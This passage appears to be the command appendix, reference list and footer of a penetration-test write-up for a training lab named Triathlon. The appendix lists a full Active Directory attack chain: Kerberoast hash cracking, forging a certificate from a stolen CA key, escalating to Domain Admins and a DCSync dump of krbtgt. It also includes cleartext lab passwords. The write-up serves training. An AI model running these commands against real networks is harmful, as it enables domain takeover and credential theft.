# Crack TGS-REP
hashcat -m 13100 kerberoast_hashes.txt -a 0 /usr/share/wordlists/rockyou.txt \
  -r /usr/share/hashcat/rules/best66.rule --potfile-path ./hashcat.pot

# Share enumeration
nxc smb 10.0.20.194 -u j.reed -p 'Utah123' --shares
nxc smb 10.0.29.244 -u j.reed -p 'Utah123' --shares

# Validate m.pearson
nxc smb 10.0.20.194 -u m.pearson -p '2silver'

# CA backup + forge
certipy ca -backup -ca tri-CA -username 'm.pearson@tri.lab' -password '2silver' \
  -dc-ip 10.0.29.244 -target SWIM-SRV.tri.lab -target-ip 10.0.20.194 -ns 10.0.29.244
certipy forge -ca-pfx tri-CA.pfx -upn 'j.reed_adm@tri.lab' \
  -sid S-1-5-21-542797205-3952052766-1175187200-1109 \
  -subject 'CN=John Admin,CN=Users,DC=tri,DC=lab' -crl 'ldap:///'

# PKINIT attempt (fails on expired DC certificate)
certipy auth -pfx j.reed_adm_forged.pfx -dc-ip 10.0.29.244 \
  -username j.reed_adm -domain tri.lab

# LDAP Schannel fallback
certipy auth -pfx j.reed_adm_forged.pfx -dc-ip 10.0.29.244 \
  -username j.reed_adm -domain tri.lab -ldap-shell
# inside shell: add_user_to_group j.reed "Domain Admins"

# DCSync
impacket-secretsdump 'tri.lab/j.reed:Utah123@10.0.29.244' -just-dc-user krbtgt

# Cleanup temporary Domain Admins membership
nxc smb 10.0.29.244 -u j.reed -p 'Utah123' \
  -x 'net group "Domain Admins" j.reed /delete /domain'
```

---

## 10. References

- USA Triathlon — 2025 U.S. Elite Triathlon National Team announcement: <https://www.usatriathlon.org/articles/news/usa-triathlon-announces-2025-u-s-elite-triathlon-national-team>
- HackSmarter — Triathlon lab page: <https://www.hacksmarter.org/courses/13a55ed5-7562-4ca4-a025-4b2b49009d3c/take>
- Jok3r Security — Triathlon writeup: <https://jok3r-security.gitbook.io/jok3r-security-docs/hacksmarter/triathlon>

---

*Report prepared for the HackSmarter Triathlon lab. All credentials, certificates, and hashes in this document are lab artifacts and should be treated as sensitive.*
